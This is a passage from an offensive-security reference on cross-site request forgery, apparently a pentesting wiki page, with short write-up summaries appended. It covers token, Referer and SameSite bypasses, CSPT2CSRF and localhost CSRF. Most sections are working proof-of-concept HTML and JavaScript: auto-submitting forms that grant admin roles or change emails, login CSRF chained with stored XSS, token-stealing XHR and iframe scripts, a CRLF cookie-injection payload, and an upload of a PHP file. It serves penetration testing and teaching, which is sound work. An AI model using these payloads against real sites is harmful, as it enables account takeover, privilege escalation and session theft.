  __csrf_token=sid:...&widgetInfoList=[{"widgetId":"https://attacker<img src onerror=alert(1)>","widgetType":"URL"}]
  ```

- Bypass by switching to GET (no token):
  
  ```http
  GET /index.php?module=Home&action=HomeAjax&file=HomeWidgetBlockList&widgetInfoList=[{"widgetId":"https://attacker<img+src+onerror=alert(1)>","widgetType":"URL"}] HTTP/1.1
  ```

Notes:
- This pattern frequently appears alongside reflected XSS where responses are incorrectly served as text/html instead of application/json.
- Pairing this with XSS greatly lowers exploitation barriers because you can deliver a single GET link that both triggers the vulnerable code path and avoids CSRF checks entirely.

---

## Defences Bypass — Lack of token

Applications might implement a mechanism to **validate tokens** when they are present. However, a vulnerability arises if the validation is skipped altogether when the token is absent. Attackers can exploit this by **removing the parameter** that carries the token, not just its value. This allows them to circumvent the validation process and conduct a Cross-Site Request Forgery (CSRF) attack effectively.

Moreover, some implementations only check that the parameter exists but don’t validate its content, so an **empty token value is accepted**. In that case, simply submitting the request with `csrf=` is enough:

```http
POST /admin/users/role HTTP/2
Host: example.com
Content-Type: application/x-www-form-urlencoded

username=guest&role=admin&csrf=
```

Minimal auto-submitting PoC (hiding navigation with history.pushState):

```html
<html>
  <body>
    <form action="https://example.com/admin/users/role" method="POST">
      <input type="hidden" name="username" value="guest" />
      <input type="hidden" name="role" value="admin" />
      <input type="hidden" name="csrf" value="" />
      <input type="submit" value="Submit request" />
    </form>
    <script>history.pushState('', '', '/'); document.forms[0].submit();</script>
  </body>
</html>
```

---

## Defences Bypass — CSRF token is not tied to the user session

Applications **not tying CSRF tokens to user sessions** present a significant **security risk**. These systems verify tokens against a **global pool** rather than ensuring each token is bound to the initiating session.

Here's how attackers exploit this:

1. **Authenticate** using their own account.
2. **Obtain a valid CSRF token** from the global pool.
3. **Use this token** in a CSRF attack against a victim.

This vulnerability allows attackers to make unauthorized requests on behalf of the victim, exploiting the application's **inadequate token validation mechanism**.

---

## Defences Bypass — Custom header token bypass

If the request is adding a **custom header** with a **token** to the request as **CSRF protection method**, then:

- Test the request without the **custom token and the header.**
- Test the request with exact **same length but different token**.

---

## Defences Bypass — Client-side CSRF / CSPT2CSRF (modern SPA-driven CSRF)

Modern applications often build authenticated requests in frontend JavaScript using **user-controlled inputs** such as URL parameters, path segments, fragments, `postMessage` data, `localStorage`, or uploaded JSON/config files. If attacker-controlled data reaches a `fetch()`/XHR path sink, the browser ends up issuing a **same-origin** request from the victim origin, which means:

- `SameSite` cookies are usually sent because the final request is same-site.
- Frontend code may automatically append custom CSRF headers or bearer tokens for you.
- `Origin` / `Referer` checks can look completely legitimate because the request is emitted by the trusted frontend.

This turns path/URL manipulation into a CSRF primitive even when classic cross-site form PoCs fail. A common pattern is chaining a **user-controlled GET sink** into a second **authenticated POST/PUT/DELETE sink**.

Quick hunting checklist:

- Instrument `fetch` / XHR and search for `../`, `%2e%2e/`, encoded slashes, or attacker-controlled full paths.
- Check whether a controlled GET sink can feed data into a second state-changing request.
- Review SPAs that parse imported dashboards, themes, or config files and later concatenate those fields into API paths.

---

## Defences Bypass — Upload gadget to CSPT2CSRF

A recent variant is to upload a file that is **accepted by server-side validation** but is still **valid JSON for the frontend**. If the frontend later `JSON.parse()`s the uploaded file and concatenates one field into an API path, simply viewing or importing that file can trigger an authenticated same-origin CSRF.

Minimal gadget ideas:

```json
{"aaa":"WEBP","_id":"../../../../admin/users/promote"}
```

```json
{ "id": "../CSPT_PAYLOAD", "%PDF": "1.4" }
```

The first shape abuses validators that only look for `WEBP` magic bytes at a fixed offset. The second abuses PDF checks that only require `%PDF` near the beginning of the file.

---

## Defences Bypass — CSRF token is verified by a cookie

Applications may implement CSRF protection by duplicating the token in both a cookie and a request parameter or by setting a CSRF cookie and verifying if the token sent in the backend corresponds to the cookie. The application validates requests by checking if the token in the request parameter aligns with the value in the cookie.

However, this method is vulnerable to CSRF attacks if the website has flaws allowing an attacker to set a CSRF cookie in the victim's browser, such as a CRLF vulnerability. The attacker can exploit this by loading a deceptive image that sets the cookie, followed by initiating the CSRF attack.

Below is an example of how an attack could be structured:

```html
<html>
  <!-- CSRF Proof of Concept - generated by Burp Suite Professional -->
  <body>
    <script>
      history.pushState("", "", "/")
    </script>
    <form action="https://example.com/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="asd&#64;asd&#46;asd" />
      <input
        type="hidden"
        name="csrf"
        value="tZqZzQ1tiPj8KFnO4FOAawq7UsYzDk8E" />
      <input type="submit" value="Submit request" />
    </form>
    <img
      src="https://example.com/?search=term%0d%0aSet-Cookie:%20csrf=tZqZzQ1tiPj8KFnO4FOAawq7UsYzDk8E"
      onerror="document.forms[0].submit();" />
  </body>
</html>
```

> [!TIP]
> Note that if the **csrf token is related with the session cookie this attack won't work** because you will need to set the victim your session, and therefore you will be attacking yourself.

---

## Defences Bypass — Content-Type change

According to [**this**](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#simple_requests), in order to **avoid preflight** requests using **POST** method these are the allowed Content-Type values:

- **`application/x-www-form-urlencoded`**
- **`multipart/form-data`**
- **`text/plain`**

However, note that the **server logic may vary** depending on the **Content-Type** used so you should try the values mentioned and others like **`application/json`**_**,**_**`text/xml`**, **`application/xml`**_._

Example (from [here](https://brycec.me/posts/corctf_2021_challenges)) of sending JSON data as text/plain:

```html
<html>
  <body>
    <form
      id="form"
      method="post"
      action="https://phpme.be.ax/"
      enctype="text/plain">
      <input
        name='{"garbageeeee":"'
        value='", "yep": "yep yep yep", "url": "https://webhook/"}' />
    </form>
    <script>
      form.submit()
    </script>
  </body>
</html>
```

---

## Defences Bypass — Referrer / Origin check bypass

**Avoid Referrer header**

Applications may validate the 'Referer' header only when it's present. To prevent a browser from sending this header, the following HTML meta tag can be used:

```xml
<meta name="referrer" content="never">
```

This ensures the `Referer` header is omitted, potentially bypassing validation checks in some applications.

**Regexp bypasses**



To place the trusted domain string inside a query parameter that will appear in the `Referer`, use a URL such as the following:

```html
<html>
  <!-- Referrer policy needed to send the query parameter in the referrer -->
  <head>
    <meta name="referrer" content="unsafe-url" />
  </head>
  <body>
    <script>
      history.pushState("", "", "/")
    </script>
    <form
      action="https://ac651f671e92bddac04a2b2e008f0069.web-security-academy.net/my-account/change-email"
      method="POST">
      <input type="hidden" name="email" value="asd&#64;asd&#46;asd" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      // You need to set this or the domain won't appear in the query of the referer header
      history.pushState(
        "",
        "",
        "?ac651f671e92bddac04a2b2e008f0069.web-security-academy.net"
      )
      document.forms[0].submit()
    </script>
  </body>
</html>
```

---

## Defences Bypass — **HEAD method bypass**

The first part of [**this CTF writeup**](https://github.com/google/google-ctf/tree/main/2023/quals/web-vegsoda/solution) explains that [Oak's source code](https://github.com/oakserver/oak/blob/main/router.ts#L281) routes **HEAD requests through GET handlers** while omitting the response body—a common behavior that is not unique to Oak. Instead of a separate handler for HEAD requests, the application invokes the GET handler and suppresses the body.

Therefore, if a GET request is being limited, you could just **send a HEAD request that will be processed as a GET request**.

---

## Defences Bypass — Browser-to-localhost / internal service CSRF

Don't limit CSRF hunting to the target origin. Desktop agents, update daemons, browser helpers, wallet software, IDE/dev servers, and admin panels often expose HTTP APIs on `127.0.0.1`, `localhost`, `0.0.0.0`, or RFC1918 addresses and trust that **only the local user** can reach them.

Classic CSRF normally abuses ambient credentials, but an **unauthenticated** loopback or internal API is still exploitable: the victim browser contributes its **network position** instead of a cookie. The Same-Origin Policy may prevent the attacker from reading the response, but it does not stop a CORS-safelisted request from reaching the service and triggering a side effect.

During source review, correlate the following patterns across routes and server initialization rather than checking handlers in isolation:

- State-changing command, script, sequence, device-control, or administrative routes with no authentication, authorization, CSRF token, or strict `Origin` validation.
- `Origin` validation that reflects arbitrary origins, accepts `null`, or uses substring/regex matching instead of parsing the origin and comparing it against an exact allowlist.
- Handlers accepting `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain`; browsers can submit these CORS-safelisted content types without an `OPTIONS` preflight when the other simple-request constraints are met.
- Request fields flowing directly into command buses, interpreters, script runners, or subprocess arguments. Distinguish an application command dispatcher from arbitrary shell execution and report only the operations its configured command set exposes.
- Listener configuration that is read but never reaches the final server/socket constructor. Confirm the effective exposure at runtime (for example, with `ss -lntp`) because a hardcoded `0.0.0.0` bind defeats an intended loopback-only setting.
- Inconsistent treatment of loopback names and addresses. Test the exact destinations the client may use, such as `localhost`, `127.0.0.1`, other `127.0.0.0/8` addresses, and `[::1]`; application checks and browser local-network protections may not classify every spelling identically.

Use an auto-submitting form for a **blind**, preflight-free probe and choose a harmless action whose side effect can be confirmed in service or audit logs:

```html
<iframe name="sink" hidden></iframe>
<form id="f" action="http://127.0.0.1:PORT/SENSITIVE_ROUTE"
      method="POST" target="sink">
  <input type="hidden" name="PARAMETER" value="HARMLESS_ACTION">
</form>
<script>document.getElementById("f").submit()</script>
```

The same primitive can be tested with `fetch()` while deliberately keeping the request CORS-safelisted. The response will be opaque, so confirm the side effect separately:

```javascript
fetch("http://127.0.0.1:PORT/SENSITIVE_ROUTE", {
  method: "POST",
  mode: "no-cors",
  headers: { "Content-Type": "application/x-www-form-urlencoded" },
  body: new URLSearchParams({ PARAMETER: "HARMLESS_ACTION" })
})
```

Do not change that probe to `Content-Type: application/json`: JSON is not a CORS-safelisted request content type and normally causes a preflight, which can prevent the state-changing request from being sent.

Do not assume that preflight-free means universally deliverable. Supporting browsers can gate public-to-local and public-to-loopback requests behind **Local Network Access** permissions (including form submissions and subframe navigation), and enterprise policy or an earlier permission decision can change the result. Test the exact victim browser and policy state.

Validate the primitive with a real or headless browser: record requests to the target origin, assert that the `POST` arrives, count any `OPTIONS` requests, and verify the harmless server-side effect independently. A successful action does not require response access, and direct network isolation is insufficient when an operator's browser can route to the service.

For another real-world case study, check [this page about browser-to-localhost abuse](../windows-hardening/windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md).

---

## **Exploit Examples** — Stored CSRF via user-generated HTML

When rich-text editors or HTML injection are allowed, you can persist a passive fetch that hits a vulnerable GET endpoint. Any user who views the content will automatically perform the request with their cookies.

- If the app uses a global CSRF token that is not bound to the user session, the same token may work for all users, making stored CSRF reliable across victims.

Minimal example that changes the viewer’s email when loaded:

```html
<img src="https://example.com/account/settings?newEmail=attacker@example.com" alt="">
```

---

## **Exploit Examples** — Login CSRF chained with stored XSS

Login CSRF alone may be low impact, but chaining it with an authenticated stored XSS becomes powerful: force the victim to authenticate into an attacker-controlled account; once in that context, a stored XSS in an authenticated page executes and can steal tokens, hijack the session, or escalate privileges.

- Ensure the login endpoint is CSRF-able (no per-session token or origin check) and no user interaction gates block it.
- After forced login, auto-navigate to a page containing the attacker’s stored XSS payload.

Minimal login-CSRF PoC:

```html
<html>
  <body>
    <form action="https://example.com/login" method="POST">
      <input type="hidden" name="username" value="attacker@example.com" />
      <input type="hidden" name="password" value="StrongPass123!" />
      <input type="submit" value="Login" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
      // Optionally redirect to a page with stored XSS in the attacker account
      // location = 'https://example.com/app/inbox';
    </script>
  </body>
</html>
```

---

## **Exploit Examples** — **Exfiltrating CSRF Token**

If a **CSRF token** is being used as **defence** you could try to **exfiltrate it** abusing a [**XSS**](xss-cross-site-scripting/index.html#xss-stealing-csrf-tokens) vulnerability or a [**Dangling Markup**](dangling-markup-html-scriptless-injection/index.html) vulnerability.

---

## **Exploit Examples** — **GET using HTML tags**

```xml
<img src="http://google.es?param=VALUE" style="display:none" />
<h1>404 - Page not found</h1>
The URL you are requesting is no longer available
```

Other HTML5 tags that can be used to automatically send a GET request are:

```html
<iframe src="..."></iframe>
<script src="..."></script>
<img src="..." alt="" />
<embed src="..." />
<audio src="...">
  <video src="...">
    <source src="..." type="..." />
    <video poster="...">
      <link rel="stylesheet" href="..." />
      <object data="...">
        <body background="...">
          <div style="background: url('...');"></div>
          <style>
            body {
              background: url("...");
            }
          </style>
          <bgsound src="...">
            <track src="..." kind="subtitles" />
            <input type="image" src="..." alt="Submit Button"
          /></bgsound>
        </body>
      </object>
    </video>
  </video>
</audio>
```

---

## **Exploit Examples** — Form GET request

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <script>
      history.pushState("", "", "/")
    </script>
    <form method="GET" action="https://victim.net/email/change-email">
      <input type="hidden" name="email" value="some@email.com" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      document.forms[0].submit()
    </script>
  </body>
</html>
```

---

## **Exploit Examples** — Form POST request

```html
<html>
  <body>
    <script>
      history.pushState("", "", "/")
    </script>
    <form
      method="POST"
      action="https://victim.net/email/change-email"
      id="csrfform">
      <input
        type="hidden"
        name="email"
        value="some@email.com"
        autofocus
        onfocus="csrfform.submit();" />
      <!-- Way 1 to autosubmit -->
      <input type="submit" value="Submit request" />
      <img src="x" onerror="csrfform.submit();" />
      <!-- Way 2 to autosubmit -->
    </form>
    <script>
      document.forms[0].submit() //Way 3 to autosubmit
    </script>
  </body>
</html>
```

---

## **Exploit Examples** — Form POST request through iframe

```html
<!-- 
The request is sent through the iframe without reloading the page 
-->
<html>
  <body>
    <iframe style="display:none" name="csrfframe"></iframe>
    <form method="POST" action="/change-email" id="csrfform" target="csrfframe">
      <input
        type="hidden"
        name="email"
        value="some@email.com"
        autofocus
        onfocus="csrfform.submit();" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      document.forms[0].submit()
    </script>
  </body>
</html>
```

---

## **Exploit Examples** — multipart/form-data POST request

```javascript
myFormData = new FormData()
var blob = new Blob(["<?php phpinfo(); ?>"], { type: "text/text" })
myFormData.append("newAttachment", blob, "pwned.php")
fetch("http://example/some/path", {
  method: "post",
  body: myFormData,
  credentials: "include",
  headers: { "Content-Type": "application/x-www-form-urlencoded" },
  mode: "no-cors",
})
```

---

## **Exploit Examples** — multipart/form-data POST request v2

```javascript
// https://www.exploit-db.com/exploits/20009
var fileSize = fileData.length,
  boundary = "OWNEDBYOFFSEC",
  xhr = new XMLHttpRequest()
xhr.withCredentials = true
xhr.open("POST", url, true)
//  MIME POST request.
xhr.setRequestHeader(
  "Content-Type",
  "multipart/form-data, boundary=" + boundary
)
xhr.setRequestHeader("Content-Length", fileSize)
var body = "--" + boundary + "\r\n"
body +=
  'Content-Disposition: form-data; name="' +
  nameVar +
  '"; filename="' +
  fileName +
  '"\r\n'
body += "Content-Type: " + ctype + "\r\n\r\n"
body += fileData + "\r\n"
body += "--" + boundary + "--"

//xhr.send(body);
xhr.sendAsBinary(body)
```

---

## **Exploit Examples** — Form POST request from within an iframe

```html
<--! expl.html -->

<body onload="envia()">
  <form
    method="POST"
    id="formulario"
    action="http://aplicacion.example.com/cambia_pwd.php">
    <input type="text" id="pwd" name="pwd" value="otra nueva" />
  </form>
  <body>
    <script>
      function envia() {
        document.getElementById("formulario").submit()
      }
    </script>

    <!-- public.html -->
    <iframe src="2-1.html" style="position:absolute;top:-5000"> </iframe>
    <h1>Sitio bajo mantenimiento. Disculpe las molestias</h1>
  </body>
</body>
```

---

## **Exploit Examples** — **Steal CSRF Token and send a POST request**

```javascript
function submitFormWithTokenJS(token) {
  var xhr = new XMLHttpRequest()
  xhr.open("POST", POST_URL, true)
  xhr.withCredentials = true

  // Send the proper header information along with the request
  xhr.setRequestHeader("Content-type", "application/x-www-form-urlencoded")

  // This is for debugging and can be removed
  xhr.onreadystatechange = function () {
    if (xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200) {
      //console.log(xhr.responseText);
    }
  }

  xhr.send("token=" + token + "&otherparama=heyyyy")
}

function getTokenJS() {
  var xhr = new XMLHttpRequest()
  // This tells it to return the response as an HTML document
  xhr.responseType = "document"
  xhr.withCredentials = true
  // true on the end of here makes the call asynchronous
  xhr.open("GET", GET_URL, true)
  xhr.onload = function (e) {
    if (xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200) {
      // Get the document from the response
      page = xhr.response
      // Get the input element
      input = page.getElementById("token")
      // Show the token
      //console.log("The token is: " + input.value);
      // Use the token to submit the form
      submitFormWithTokenJS(input.value)
    }
  }
  // Make the request
  xhr.send(null)
}

var GET_URL = "http://google.com?param=VALUE"
var POST_URL = "http://google.com?param=VALUE"
getTokenJS()
```

---

## **Exploit Examples** — **Steal CSRF Token and send a Post request using an iframe, a form and Ajax**

```html
<form
  id="form1"
  action="http://google.com?param=VALUE"
  method="post"
  enctype="multipart/form-data">
  <input type="text" name="username" value="AA" />
  <input type="checkbox" name="status" checked="checked" />
  <input id="token" type="hidden" name="token" value="" />
</form>

<script type="text/javascript">
  function f1() {
    x1 = document.getElementById("i1")
    x1d = x1.contentWindow || x1.contentDocument
    t = x1d.document.getElementById("token").value

    document.getElementById("token").value = t
    document.getElementById("form1").submit()
  }
</script>
<iframe
  id="i1"
  style="display:none"
  src="http://google.com?param=VALUE"
  onload="javascript:f1();"></iframe>
```

---

## **Exploit Examples** — **Steal CSRF Token and send a POST request using an iframe and a form**

```html
<iframe
  id="iframe"
  src="http://google.com?param=VALUE"
  width="500"
  height="500"
  onload="read()"></iframe>

<script>
  function read() {
    var name = "admin2"
    var token =
      document.getElementById("iframe").contentDocument.forms[0].token.value
    document.writeln(
      '<form width="0" height="0" method="post" action="http://www.yoursebsite.com/check.php"  enctype="multipart/form-data">'
    )
    document.writeln(
      '<input id="username" type="text" name="username" value="' +
        name +
        '" /><br />'
    )
    document.writeln(
      '<input id="token" type="hidden" name="token" value="' + token + '" />'
    )
    document.writeln(
      '<input type="submit" name="submit" value="Submit" /><br/>'
    )
    document.writeln("</form>")
    document.forms[0].submit.click()
  }
</script>
```

---

## **Exploit Examples** — CSRF with Socket.IO

```html
<script src="https://cdn.jsdelivr.net/npm/socket.io-client@2/dist/socket.io.js"></script>
<script>
  let socket = io("http://six.jh2i.com:50022/test")

  const username = "admin"

  socket.on("connect", () => {
    console.log("connected!")
    socket.emit("join", {
      room: username,
    })
    socket.emit("my_room_event", {
      data: "!flag",
      room: username,
    })
  })
</script>
```

---

## Tools <a href="#tools" id="tools"></a>

Use purpose-built tooling and hands-on labs to validate PoCs without losing browser-specific behavior.

- [https://github.com/0xInfection/XSRFProbe](https://github.com/0xInfection/XSRFProbe)
- [https://github.com/merttasci/csrf-poc-generator](https://github.com/merttasci/csrf-poc-generator)
- [Burp Suite Professional – Generate CSRF PoCs](https://portswigger.net/burp)
- [https://github.com/doyensec/eval-villain](https://github.com/doyensec/eval-villain) - Useful to instrument `fetch` / XHR sinks while hunting CSPT2CSRF in SPAs.
- [https://github.com/doyensec/CSPTBurpExtension](https://github.com/doyensec/CSPTBurpExtension) - Useful to correlate client-controlled sources with later request-path sinks.

---

## CSRF protection bypass checklist

Before declaring CSRF dead, check: is the token actually validated server-side (remove it entirely)? Does validation depend on the request method (switch POST to GET, or add `_method=PUT`)? Is the token tied to the user session (use your own token with the victim's session)? Is it tied to a cookie the attacker can set (double-submit cookie without signing)? Can the token be predicted or reused across accounts? Also test SameSite: `Lax` still allows top-level GET navigation, and `None` without `Secure` can be forced. A token that is present but never compared is the most common finding.

> Source: https://infosecwriteups.com/bypassing-csrf-protection-i-bc014384d0aa

---

## Two cheap CSRF token bypasses: change the method, or reuse a token

Two techniques that pass most CSRF protections without touching the server's logic. First: change the request method. A form protected with a token in the body can be replayed as a GET with the token removed from the cookie and the query string - if the server only validates the token on POST, the action goes through. Second: reuse a token. Capture a CSRF token from a page (or from another user's session, or one that has already expired) and submit it with your own request: many implementations compare the token with the session but never check its age or its single use. Test both on every form that looks protected, and note that a synchroniser token must be bound to the session, expire, and be consumed after use.

> Source: https://medium.com/mii-cybersec/how-i-bypassed-csrf-token-2-ways-b87ac04969a8

---

## 9 CSRF protection bypass methods

When a state-changing request exists with cookie-only session handling and no unguessable parameters, try in order: (1) check whether the token is constant per session (reuse it); (2) delete the token value or parameter entirely (csrf= or drop the field); (3) change the token to an arbitrary value (server may only check presence); (4) if csrf + csrfKey are separate (token in a cookie), inject the key cookie via CRLF: /?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR-KEY%3b%20SameSite=None then submit the form with your csrf value; (5) change the HTTP method (POST to GET or others); plus method/parameter-pairing, path-normalization and content-type variations - validate each with the actual response status (302 vs 200).

> Source: https://medium.com/@0x7irix/my-methodology-to-bypass-csrf-957b4e552ae7

---

## Self-service state changes (self-ban, self-deactivate, self-delete) are prime CSRF targets

Features designed to let users act on their OWN account (Self Ban for 24h, self-deactivate, self-delete, logout-all-sessions) carry a built-in impact when CSRF-able: the design assumption is 'the victim is doing this to themselves', which is exactly what CSRF breaks. Intercept the self-action request (drop it so you do not ban yourself), generate the CSRF PoC form (Burp Engagement Tools), and confirm the state change on a second logged-in account. Low severity individually, but the shape applies to every self-service destructive action in profile/settings pages.

> Source: https://medium.com/@mdsafiulislam9252/how-i-banned-any-user-for-24-hours-using-a-simple-csrf-attack-388fec74f497

---

## SameSite=Lax bypass via GraphQL Automatic Persisted Queries - the APQ GET channel accepted MUTATIONS, turning every token-less mutation into a top-level-GET cross-site request (Bugcrowd)

THE SETUP: a GraphQL API with NO CSRF tokens on any request; the truly sensitive mutations (email/password change) demanded the OLD PASSWORD - a user-known value that doubles as an anti-CSRF challenge - but username changes, phone-number changes and basket mutations had no such protection. The ONLY remaining defense: the auth cookie was SameSite=Lax, and the API was POST-only, and Lax cookies ride only top-level SAFE (GET/HEAD) navigations - so POST-only looked safe. THE BYPASS: Apollo Automatic Persisted Queries (APQ). APQ nominally exists to let clients send QUERIES as cheap GET requests (query + variables + extensions in URL params, the query identified by extensions.persistedQuery.sha256Hash) - but this server's APQ implementation accepted MUTATIONS through the GET channel too. PoC: an auto-submitting <form method=GET action=https://target/graphql> carrying the mutation text in query=, its arguments in variables=, and extensions={"persistedQuery":{"sha256Hash":<sha256 of the query string - computed by the attacker, it is just the hash of the query text>}} - the victim's browser performs a TOP-LEVEL GET NAVIGATION, Lax attaches the cookie, the mutation executes cross-site (username/phone changed = account-takeover foothold). THE PATTERN: whenever an API is POST-only and Lax-protected, ENUMERATE THE GET CARRIERS for state changes - for GraphQL specifically, probe APQ with a MUTATION (APQ is query-only by design; servers routinely forget to enforce that on the GET path); for REST, probe GET-accepted variants of state-changing endpoints. The sha256 'protection' is not a protection: the hash is self-computed from the query string you already control.

> Source: https://medium.com/@ismailismailgamal52/how-i-found-a-csrf-via-a-misconfiguration-in-graphql-42676a1e12b7
